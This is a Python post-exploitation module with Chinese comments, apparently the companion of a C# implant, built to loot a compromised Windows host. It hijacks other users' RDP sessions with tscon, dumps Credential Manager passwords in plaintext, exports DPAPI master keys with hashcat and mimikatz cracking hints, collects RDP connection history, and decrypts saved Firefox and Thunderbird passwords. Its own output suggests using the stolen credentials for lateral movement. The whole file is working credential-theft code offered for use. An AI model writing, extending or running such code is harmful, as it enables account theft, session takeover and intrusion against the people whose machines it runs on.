# 落地之后真正能换钱的东西。和 C# 侧 YjPost.cs 是同一套逻辑，
# 但这里走 ctypes 直接调原生 API，不依赖 schtasks / mimikatz / 外部工具。
#
# 五个模块，彼此完全独立：
#   ① session  会话枚举 + tscon 劫持
#   ② cred     凭据管理器（CredEnumerate），RDP 保存的密码就在这里
#   ③ dpapi    DPAPI 主密钥导出（%APPDATA%\Microsoft\Protect\<SID>）
#   ④ rdp      RDP 连接历史（注册表 + Default.rdp）
#   ⑤ firefox  Firefox 保存的密码（key4.db + logins.json，纯本机解）
#
# 任何一个模块失败都不影响其余，因为失败原因互不相干。

import base64
import ctypes
import ctypes.wintypes as wt
import json
import os
import struct
import subprocess

# ----------------------------------------------------------------- 助手 ----

def _is_win():
    return os.name == "nt"

def _fit(s, w):
    """中文按两格算，否则表格会歪。"""
    vis = 0
    for ch in s:
        vis += 2 if ord(ch) > 0x2E80 else 1
    return s if vis >= w else s + " " * (w - vis)

# ---------------------------------------------------------- ① 会话劫持 ----

WTS_CURRENT_SERVER = 0
WTS_ACTIVE = 0
WTS_DISCONNECTED = 4

# WTS_INFO_CLASS
WTSUserName = 5
WTSDomainName = 7
WTSClientName = 10

STATE_NAMES = {
    0: "Active", 1: "Connected", 2: "ConnectQuery", 3: "Shadow",
    4: "Disconnected", 5: "Idle", 6: "Listen", 7: "Reset", 8: "Down", 9: "Init",
}

class _WTS_SESSION_INFO(ctypes.Structure):
    _fields_ = [
        ("SessionId", wt.DWORD),
        ("pWinStationName", wt.LPWSTR),
        ("State", ctypes.c_int),
    ]

def _wts_lib():
    lib = ctypes.WinDLL("wtsapi32.dll")
    lib.WTSEnumerateSessionsW.argtypes = [
        wt.HANDLE, wt.DWORD, wt.DWORD,
        ctypes.POINTER(ctypes.POINTER(_WTS_SESSION_INFO)), ctypes.POINTER(wt.DWORD)]
    lib.WTSEnumerateSessionsW.restype = wt.BOOL
    lib.WTSQuerySessionInformationW.argtypes = [
        wt.HANDLE, wt.DWORD, ctypes.c_int,
        ctypes.POINTER(wt.LPWSTR), ctypes.POINTER(wt.DWORD)]
    lib.WTSQuerySessionInformationW.restype = wt.BOOL
    lib.WTSFreeMemory.argtypes = [wt.LPVOID]
    lib.WTSFreeMemory.restype = None
    return lib


def sessions():
    """枚举本机会话，返回 (文本, [(sid, state), ...])。"""
    if not _is_win():
        return "仅 Windows 支持\n", []
    lib = _wts_lib()
    pInfo = ctypes.POINTER(_WTS_SESSION_INFO)()
    count = wt.DWORD(0)
    if not lib.WTSEnumerateSessionsW(WTS_CURRENT_SERVER, 0, 1,
                                     ctypes.byref(pInfo), ctypes.byref(count)):
        return "[FAIL] WTSEnumerateSessions 失败\n", []

    lines = ["会话  状态          用户                 来源",
             "----  ------------  -------------------  --------------------"]
    out = []
    try:
        for i in range(count.value):
            si = pInfo[i]
            sid = si.SessionId
            user = _qs(lib, sid, WTSUserName)
            dom = _qs(lib, sid, WTSDomainName)
            cli = _qs(lib, sid, WTSClientName)
            if dom and user:
                user = dom + "\\" + user
            user = user or "（未登录）"
            cli = cli or "-"
            st = STATE_NAMES.get(si.State, "?%d" % si.State)
            lines.append("%-6d%-14s%s  %s" % (sid, st, _fit(user, 21), cli))
            out.append((sid, si.State))
    finally:
        lib.WTSFreeMemory(pInfo)
    return "\n".join(lines) + "\n", out


def _qs(lib, sid, cls):
    p = wt.LPWSTR()
    n = wt.DWORD(0)
    if not lib.WTSQuerySessionInformationW(WTS_CURRENT_SERVER, sid, cls,
                                           ctypes.byref(p), ctypes.byref(n)):
        return ""
    try:
        return p.value or ""
    finally:
        lib.WTSFreeMemory(p)


def _current_sid():
    try:
        return ctypes.windll.kernel32.WTSGetActiveConsoleSessionId()
    except Exception:
        return 0


def ts_hijack(src=0, dst=0):
    """tscon 劫持。src=0 自动挑（优先 Active，其次 Disconnected）。"""
    if not _is_win():
        return "仅 Windows 支持\n"
    out = ["===== 会话劫持 ====="]
    try:
        out.append("当前身份 : %s" % os.environ.get("USERNAME", "?"))
    except Exception:
        pass

    me = _current_sid()
    out.append("当前会话 : %d" % me)
    out.append("")

    tbl, all_s = sessions()
    out.append(tbl.rstrip("\n"))
    if not all_s:
        return "\n".join(out) + "\n"

    dst = dst or me
    if not src:
        active = disc = 0
        for sid, st in all_s:
            if sid == dst:
                continue
            if st == WTS_ACTIVE and not active:
                active = sid
            if st == WTS_DISCONNECTED and not disc:
                disc = sid
        src = active or disc

    out.append("")
    if not src:
        out.append("没有可劫持的会话（除自己之外全是 Idle / Listen）。")
        out.append("等目标用户登录后再来，或先开一个 RDP 会话。")
        return "\n".join(out) + "\n"

    exe = os.path.join(os.environ.get("SystemRoot", r"C:\Windows"), "System32", "tscon.exe")
    if not os.path.isfile(exe):
        out.append("[FAIL] 找不到 %s" % exe)
        return "\n".join(out) + "\n"

    args = "%d /dest:%d" % (src, dst)

    # tscon 免密接管别的会话要 SYSTEM。普通用户跑下去只会静默失败，
    # 还在事件日志里留一条「会话重定向被拒」，不如提前说清楚。
    is_admin = False
    try:
        is_admin = bool(ctypes.windll.shell32.IsUserAnAdmin())
    except Exception:
        pass
    if not is_admin:
        out.append("[WARN] 当前不是管理员。tscon 免密接管要 SYSTEM 权限，"
                   "这次多半会失败——先提权再执行。")
    out.append("执行 : tscon.exe %s" % args)
    try:
        p = subprocess.run([exe] + args.split(), capture_output=True, timeout=20)
        msg = (p.stdout or b"").decode("mbcs", "replace").strip()
        if msg:
            out.append("输出 : %s" % msg)
    except Exception as exc:
        out.append("[WARN] tscon 调用异常: %s" % exc)

    # tscon 成功时不说话，只能靠会话状态反推
    import time
    time.sleep(1.2)
    _, after = sessions()
    still = any(sid == src and st == WTS_ACTIVE for sid, st in after)
    out.append("[WARN] 源会话仍是 Active。多半权限不够：tscon 免密要 SYSTEM。"
               if still else
               "[OK]   源会话已不在 Active，劫持应当生效（现在切到目标桌面看看）")
    return "\n".join(out) + "\n"


# -------------------------------------------------------- ② 凭据管理器 ----

CRED_TYPE_NAMES = {
    1: "generic", 2: "domain-pwd", 3: "domain-cert",
    4: "domain-visible", 5: "generic-cert", 6: "domain-ext",
}


class _FILETIME(ctypes.Structure):
    _fields_ = [("dwLowDateTime", wt.DWORD), ("dwHighDateTime", wt.DWORD)]


class _CREDENTIAL(ctypes.Structure):
    _fields_ = [
        ("Flags", wt.DWORD),
        ("Type", wt.DWORD),
        ("TargetName", wt.LPWSTR),
        ("Comment", wt.LPWSTR),
        ("LastWritten", _FILETIME),
        ("CredentialBlobSize", wt.DWORD),
        ("CredentialBlob", ctypes.POINTER(ctypes.c_byte)),
        ("Persist", wt.DWORD),
        ("AttributeCount", wt.DWORD),
        ("Attributes", wt.LPVOID),
        ("TargetAlias", wt.LPWSTR),
        ("UserName", wt.LPWSTR),
    ]


def cred_man():
    """CredEnumerate 一把捞完。TERMSRV/* 就是 RDP 保存的密码。"""
    if not _is_win():
        return "仅 Windows 支持\n"
    adv = ctypes.WinDLL("advapi32.dll")
    adv.CredEnumerateW.argtypes = [wt.LPCWSTR, wt.DWORD,
                                   ctypes.POINTER(wt.DWORD),
                                   ctypes.POINTER(ctypes.POINTER(ctypes.POINTER(_CREDENTIAL)))]
    adv.CredEnumerateW.restype = wt.BOOL
    adv.CredFree.argtypes = [wt.LPVOID]
    adv.CredFree.restype = None

    count = wt.DWORD(0)
    pCreds = ctypes.POINTER(ctypes.POINTER(_CREDENTIAL))()
    if not adv.CredEnumerateW(None, 0, ctypes.byref(count), ctypes.byref(pCreds)):
        err = ctypes.get_last_error() or ctypes.windll.kernel32.GetLastError()
        if err == 1168:
            return "这台机器上没有保存任何凭据。\n"
        return "[FAIL] CredEnumerate 失败 (err %d)\n" % err

    out = ["===== 凭据管理器 =====", "共 %d 条" % count.value, ""]
    rdp = plain = 0
    try:
        for i in range(count.value):
            c = pCreds[i].contents
            target = c.TargetName or ""
            user = c.UserName or ""
            alias = c.TargetAlias or ""
            size = c.CredentialBlobSize
            blob = b""
            if size and size < 1024 * 1024:
                blob = ctypes.string_at(c.CredentialBlob, size)

            if c.Type in (2, 4):
                secret = blob.decode("utf-16-le", "replace").rstrip("\x00")
            elif not blob:
                secret = "（空）"
            else:
                try:
                    txt = blob.decode("utf-8")
                    printable = all(ch >= " " or ch == "\t" for ch in txt)
                except Exception:
                    printable = False
                    txt = ""
                secret = txt if printable and txt else "<base64>" + base64.b64encode(blob).decode()

            out.append("[%d] %s" % (i + 1, target))
            out.append("    类型   : %s" % CRED_TYPE_NAMES.get(c.Type, "type%d" % c.Type))
            if user:
                out.append("    账号   : %s" % user)
            if alias:
                out.append("    别名   : %s" % alias)
            out.append("    口令   : %s" % secret)
            out.append("")

            if target.lower().startswith("termsrv/"):
                rdp += 1
                if secret and not secret.startswith("（"):
                    plain += 1
    finally:
        adv.CredFree(pCreds)

    if rdp:
        out.append("--------------------------------------------------")
        out.append("RDP 保存凭据 %d 条，其中 %d 条已直接拿到明文口令。" % (rdp, plain))
        out.append("横向直接用：mstsc /v:<主机> /admin，或 smb 命令带 user=/pass=")
    return "\n".join(out) + "\n"


# ------------------------------------------------------- ③ DPAPI 主密钥 ----

def dpapi_keys(show=False):
    """
    主密钥导出。

    这里有个坑得说清楚：%APPDATA%\\Microsoft\\Protect\\<SID>\\<GUID> 里的
    文件不是能直接喂给 CryptUnprotectData 的 blob，它是 MasterKey v2 容器
    —— 里面的加密密钥由用户口令（或域用户的 DPAPI_SYSTEM 备份密钥）
    经 PBKDF2 派生，本进程手里没这个口令，所以解不开。

    所以这里干的是导出 + 报结构，离线用 hashcat / impacket 爆破。
    真正能在本进程直接拿到明文的走 ② cred（CredEnumerate），那条路是通的。
    """
    if not _is_win():
        return "仅 Windows 支持\n"

    protect = os.path.join(os.environ.get("APPDATA", ""), "Microsoft", "Protect")
    out = ["===== DPAPI 主密钥（导出） ====="]
    if not os.path.isdir(protect):
        out.append("没有 %s（当前用户从没用过 DPAPI）" % protect)
        return "\n".join(out) + "\n"

    total = 0
    try:
        sids = sorted(os.listdir(protect))
    except Exception as exc:
        out.append("[FAIL] 列目录失败: %s" % exc)
        return "\n".join(out) + "\n"

    for sid in sids:
        d = os.path.join(protect, sid)
        if not os.path.isdir(d) or not sid.upper().startswith("S-1-"):
            continue
        out.append("")
        out.append(sid)
        try:
            files = sorted(os.listdir(d))
        except Exception:
            continue
        for name in files:
            if name.lower() == "preferred":
                continue
            f = os.path.join(d, name)
            try:
                with open(f, "rb") as fh:
                    raw = fh.read()
            except Exception as exc:
                out.append("  [FAIL] %s 读不到: %s" % (name, type(exc).__name__))
                continue
            if len(raw) < 64:
                continue
            total += 1
            ver = struct.unpack("<I", raw[0:4])[0] if len(raw) >= 4 else 0
            # 文件头之后紧跟着文件名 GUID 的 UTF-16 串，校验一下这个文件是
            # 不是它自称的那把钥匙（有人手工拷过就会对不上）。
            self_guid = ""
            try:
                tail = raw[12:12 + 72]
                self_guid = tail.decode("utf-16-le", "ignore").split("\x00")[0]
            except Exception:
                pass
            out.append("  %s  %6d 字节  v%d" % (name, len(raw), ver))
            if self_guid and self_guid.lower() != name.lower():
                out.append("         文件内 GUID %s 与文件名不符" % self_guid)
            if show:
                out.append("         " + base64.b64encode(raw).decode())

    out.append("")
    out.append("--------------------------------------------------")
    out.append("共 %d 把主密钥。" % total)
    if total and not show:
        out.append("加 show=true 把文件原文 base64 带出来，落盘后离线解。")
    if total:
        out.append("离线路径（要用户口令）：")
        out.append("  python dpapi.py masterkey -file <解密后的mk> -sid <SID> -password <口令>")
        out.append("  hashcat -m 15300 <mk> <wordlist>      # 先转 hash")
        out.append("域内机器上还能直接取备份密钥，不用口令：")
        out.append("  lsadump::backupkeys /system:<DC> /export")
        out.append("本进程内能直接读明文的走 loot what=cred。")
    return "\n".join(out) + "\n"


class _DATA_BLOB(ctypes.Structure):
    _fields_ = [("cbData", wt.DWORD), ("pbData", ctypes.POINTER(ctypes.c_byte))]


def _dpapi_unprotect(data, entropy=None):
    crypt = ctypes.WinDLL("crypt32.dll")
    crypt.CryptUnprotectData.argtypes = [
        ctypes.POINTER(_DATA_BLOB), ctypes.POINTER(wt.LPWSTR),
        ctypes.POINTER(_DATA_BLOB), wt.LPVOID, wt.LPVOID, wt.DWORD,
        ctypes.POINTER(_DATA_BLOB)]
    crypt.CryptUnprotectData.restype = wt.BOOL

    buf = ctypes.create_string_buffer(data, len(data))
    inb = _DATA_BLOB(len(data), ctypes.cast(buf, ctypes.POINTER(ctypes.c_byte)))
    outb = _DATA_BLOB()
    pEnt = None
    if entropy:
        ebuf = ctypes.create_string_buffer(entropy, len(entropy))
        pEnt = _DATA_BLOB(len(entropy), ctypes.cast(ebuf, ctypes.POINTER(ctypes.c_byte)))
    try:
        ok = crypt.CryptUnprotectData(ctypes.byref(inb), None,
                                      ctypes.byref(pEnt) if pEnt else None,
                                      None, None, 0, ctypes.byref(outb))
        if not ok:
            return None
        try:
            return ctypes.string_at(outb.pbData, outb.cbData)
        finally:
            ctypes.windll.kernel32.LocalFree(outb.pbData)
    finally:
        pass


# ---------------------------------------------------------- ④ RDP 历史 ----

def rdp_hist():
    """HKCU\\Software\\Microsoft\\Terminal Server Client\\Servers 下每台一个子键。"""
    if not _is_win():
        return "仅 Windows 支持\n"
    import winreg
    out = ["===== RDP 连接历史 ====="]
    n = 0
    try:
        k = winreg.OpenKey(winreg.HKEY_CURRENT_USER,
                           r"Software\Microsoft\Terminal Server Client\Servers")
    except OSError:
        out.append("没有连过 RDP（注册表里没有 Servers 键）")
        return "\n".join(out) + "\n"

    try:
        i = 0
        while True:
            try:
                host = winreg.EnumKey(k, i)
            except OSError:
                break
            i += 1
            n += 1
            out.append("[%d] %s" % (n, host))
            try:
                sk = winreg.OpenKey(k, host)
                for val, label in (("UsernameHint", "账号"),
                                   ("PortNumber", "端口")):
                    try:
                        v, _ = winreg.QueryValueEx(sk, val)
                        if v:
                            out.append("    %s : %s" % (label, v))
                    except OSError:
                        pass
                winreg.CloseKey(sk)
            except OSError:
                pass
            out.append("")
    finally:
        winreg.CloseKey(k)

    # Default.rdp 里偶尔留明文主机名 + 账号
    try:
        docs = os.path.join(os.environ.get("USERPROFILE", ""), "Documents")
        for fn in ("Default.rdp",):
            p = os.path.join(docs, fn)
            if not os.path.isfile(p):
                continue
            out.append("--------------------------------------------------")
            out.append("Documents\\%s 关键行：" % fn)
            with open(p, "r", errors="replace") as fh:
                for ln in fh:
                    t = ln.strip()
                    low = t.lower()
                    if (low.startswith("full address") or low.startswith("username")
                            or low.startswith("alternate shell")):
                        out.append("  " + t)
    except Exception:
        pass

    out.append("--------------------------------------------------")
    out.append("共 %d 台。口令在凭据管理器里，跑 loot what=cred 取。" % n)
    return "\n".join(out) + "\n"


# ----------------------------------------------------------- ⑤ Firefox ----

def _sqlite_rows(db):
    """
    极简 SQLite table leaf 扫描，返回 [[bytes|None, ...], ...]。
    只要够解 key4.db 那两张小表，overflow 页不处理。
    """
    rows = []
    if not db or len(db) < 100:
        return rows
    page_size = (db[16] << 8) | db[17]
    if page_size == 1:
        page_size = 65536
    if not (512 <= page_size <= 65536):
        return rows

    def varint(buf, pos):
        v = 0
        for k in range(9):
            if pos >= len(buf):
                return v, pos
            c = buf[pos]
            pos += 1
            if k == 8:
                v = (v << 8) | c
                break
            v = (v << 7) | (c & 0x7F)
            if not (c & 0x80):
                break
        return v, pos

    def size_of(t):
        if t < 0 or t in (8, 9, 10, 11):
            return 0
        if t <= 4:
            return t
        if t == 5:
            return 6
        if t in (6, 7):
            return 8
        if t % 2 == 0:
            return (t - 12) // 2
        return (t - 13) // 2

    n_pages = len(db) // page_size
    for pg in range(n_pages):
        off = pg * page_size
        if off + 8 > len(db) or db[off] != 0x0D:
            continue
        n_cell = (db[off + 3] << 8) | db[off + 4]
        ptr = off + 8
        for _ in range(n_cell):
            if ptr + 2 > len(db):
                break
            cell_off = (db[ptr] << 8) | db[ptr + 1]
            ptr += 2
            pos = off + cell_off
            if pos <= 0 or pos >= len(db):
                continue
            _, pos = varint(db, pos)      # payload 长度
            _, pos = varint(db, pos)      # rowid
            hdr_start = pos
            hdr_len, pos = varint(db, pos)
            hdr_end = hdr_start + hdr_len
            if hdr_end > len(db):
                continue
            types = []
            while pos < hdr_end:
                t, pos = varint(db, pos)
                types.append(t)
            body = hdr_end
            vals = []
            broken = False
            for t in types:
                sz = size_of(t)
                if body + sz > len(db):
                    broken = True
                    break
                vals.append(db[body:body + sz] if sz else b"")
                body += sz
            if not broken:
                rows.append(vals)
    return rows


def _der_octets(d):
    """极简 DER：取顶层 SEQUENCE 里的 OCTET STRING 串。"""
    res = []
    if not d or len(d) < 2 or d[0] != 0x30:
        return res
    i = 1

    def rdlen(i):
        if i >= len(d):
            return 0, i
        b = d[i]
        i += 1
        if not (b & 0x80):
            return b, i
        n = b & 0x7F
        v = 0
        for _ in range(n):
            if i >= len(d):
                break
            v = (v << 8) | d[i]
            i += 1
        return v, i

    ln, i = rdlen(i)
    end = min(i + ln, len(d))
    while i < end and d[i] == 0x04:
        i += 1
        l, i = rdlen(i)
        if l <= 0 or i + l > len(d):
            break
        res.append(d[i:i + l])
        i += l
    return res


def _firefox_key(db):
    """从 key4.db 算出 24 字节 AES key。设了主密码就解不出来。"""
    import hashlib
    rows = _sqlite_rows(db)
    if not rows:
        return None, "key4.db 解析不出任何行"

    global_salt = None
    for r in rows:
        if len(r) >= 2 and r[1] and len(r[1]) >= 8:
            global_salt = r[1]
            break
    if not global_salt:
        return None, "metadata 表里找不到 globalSalt"

    a11 = None
    for r in rows:
        if len(r) >= 4 and r[3] and len(r[3]) > 32 and r[3][0] == 0x30:
            a11 = r[3]
            break
    if a11 is None:
        for r in rows:
            for c in r:
                if c and len(c) > 32 and c[0] == 0x30:
                    if a11 is None or len(c) > len(a11):
                        a11 = c
    if a11 is None:
        return None, "nssPrivate 表里找不到 a11"

    parts = _der_octets(a11)
    if len(parts) < 3:
        return None, "a11 的 DER 结构异常（%d 段，至少 3 段）" % len(parts)
    iv, ct = parts[1], parts[2]
    if len(iv) < 8 or not ct or len(ct) % 8:
        return None, "IV/密文长度不对（iv=%d ct=%d）" % (len(iv), len(ct))

    hp = hashlib.sha1(global_salt).digest()
    salt = global_salt + iv
    k3 = hashlib.pbkdf2_hmac("sha1", hp, salt, 1, 24)

    try:
        from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes
        dec = Cipher(algorithms.TripleDES(k3), modes.CBC(iv)).decryptor()
        plain = dec.update(ct) + dec.finalize()
    except Exception:
        plain = _tdes_cbc(k3, iv, ct)
        if plain is None:
            return None, "3DES 解密失败（没有 cryptography 库，内置实现也不认这个块）"

    for p in _der_octets(plain):
        if len(p) == 24:
            return p, ""
    if len(plain) >= 24:
        return plain[:24], ""
    return None, "3DES 解出来的内容里没有 24 字节 key"


def _tdes_cbc(key, iv, ct):
    """
    没有 cryptography 时的兜底：用 Crypto.Cipher 或者纯 Python 3DES。
    两条都不通就返回 None —— 不要在这里硬写一个半吊子的 3DES，
    解错了比解不出更糟（会拿到一堆垃圾当密码报上去）。
    """
    try:
        from Crypto.Cipher import DES3
        return DES3.new(key, DES3.MODE_CBC, iv).decrypt(ct)
    except Exception:
        return None


def _ff_dec(key, b64):
    if not b64:
        return None
    try:
        raw = base64.b64decode(b64)
    except Exception:
        return None
    if len(raw) < 20 or raw[:3] != b"v10":
        return None
    iv, ct = raw[3:19], raw[19:]
    try:
        from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes
        d = Cipher(algorithms.AES(key), modes.CBC(iv)).decryptor()
        p = d.update(ct) + d.finalize()
        return p[:-p[-1]].decode("utf-8", "replace")
    except Exception:
        pass
    try:
        from Crypto.Cipher import AES
        p = AES.new(key, AES.MODE_CBC, iv).decrypt(ct)
        return p[:-p[-1]].decode("utf-8", "replace")
    except Exception:
        return None


def _nss_pass(root, title):
    out = ["===== %s =====" % title]
    if not os.path.isdir(root):
        out.append("没有 %s（没安装或没跑过）" % root)
        return "\n".join(out) + "\n"

    total = 0
    for prof in sorted(os.listdir(root)):
        pdir = os.path.join(root, prof)
        keydb = os.path.join(pdir, "key4.db")
        logins = os.path.join(pdir, "logins.json")
        if not (os.path.isfile(keydb) and os.path.isfile(logins)):
            continue
        out.append("")
        out.append(prof)

        try:
            with open(keydb, "rb") as fh:
                kdb = fh.read()
        except Exception as exc:
            out.append("  [FAIL] key4.db 读不到: %s" % type(exc).__name__)
            continue
        try:
            with open(logins, "r", encoding="utf-8", errors="replace") as fh:
                lj = json.load(fh)
        except Exception as exc:
            out.append("  [FAIL] logins.json 读不到: %s" % type(exc).__name__)
            continue

        key, why = _firefox_key(kdb)
        if not key:
            out.append("  [FAIL] 解不出 AES key：%s" % why)
            out.append("         多半是设了主密码，这一步绕不过去。")
            continue
        out.append("  [OK]   AES key 已解出（未设主密码）")

        items = lj.get("logins") or []
        got = 0
        for it in items:
            host = it.get("hostname", "")
            user = _ff_dec(key, it.get("encryptedUsername", ""))
            pw = _ff_dec(key, it.get("encryptedPassword", ""))
            if user is None and pw is None:
                continue
            got += 1
            out.append("  %s" % host)
            out.append("    %s : %s" % (user or "?", pw or "?"))
        total += got
        out.append("  解出 %d/%d 条" % (got, len(items)))

    out.append("")
    out.append("共 %d 条可用密码。" % total)
    return "\n".join(out) + "\n"


def firefox_pass():
    if not _is_win(): return "仅 Windows 支持\n"
    return _nss_pass(os.path.join(os.environ.get("APPDATA", ""), "Mozilla", "Firefox", "Profiles"), "Firefox 密码")


def thunderbird_pass():
    if not _is_win(): return "仅 Windows 支持\n"
    return _nss_pass(os.path.join(os.environ.get("APPDATA", ""), "Thunderbird", "Profiles"), "Thunderbird 邮箱密码")


# --------------------------------------------------------------- 入口 ----

def loot(what="all", session=0, dest=0, show=False):
    """五个模块各自独立跑。哪个失败都不影响其余。"""
    what = (what or "all").lower()
    do_all = what == "all"
    chunks = []

    def run(name, fn):
        if not (do_all or what == name):
            return
        try:
            chunks.append(fn())
        except Exception as exc:
            chunks.append("[FAIL] %s 异常: %s: %s\n"
                          % (name, type(exc).__name__, exc))

    run("session", lambda: ts_hijack(int(session or 0), int(dest or 0)))
    run("cred", cred_man)
    run("dpapi", lambda: dpapi_keys(bool(show)))
    run("rdp", rdp_hist)
    run("firefox", firefox_pass)
    run("thunderbird", thunderbird_pass)

    if not chunks:
        return "[FAIL] what 只接受 all / session / cred / dpapi / rdp / firefox / thunderbird\n"
    return "\n".join(chunks)
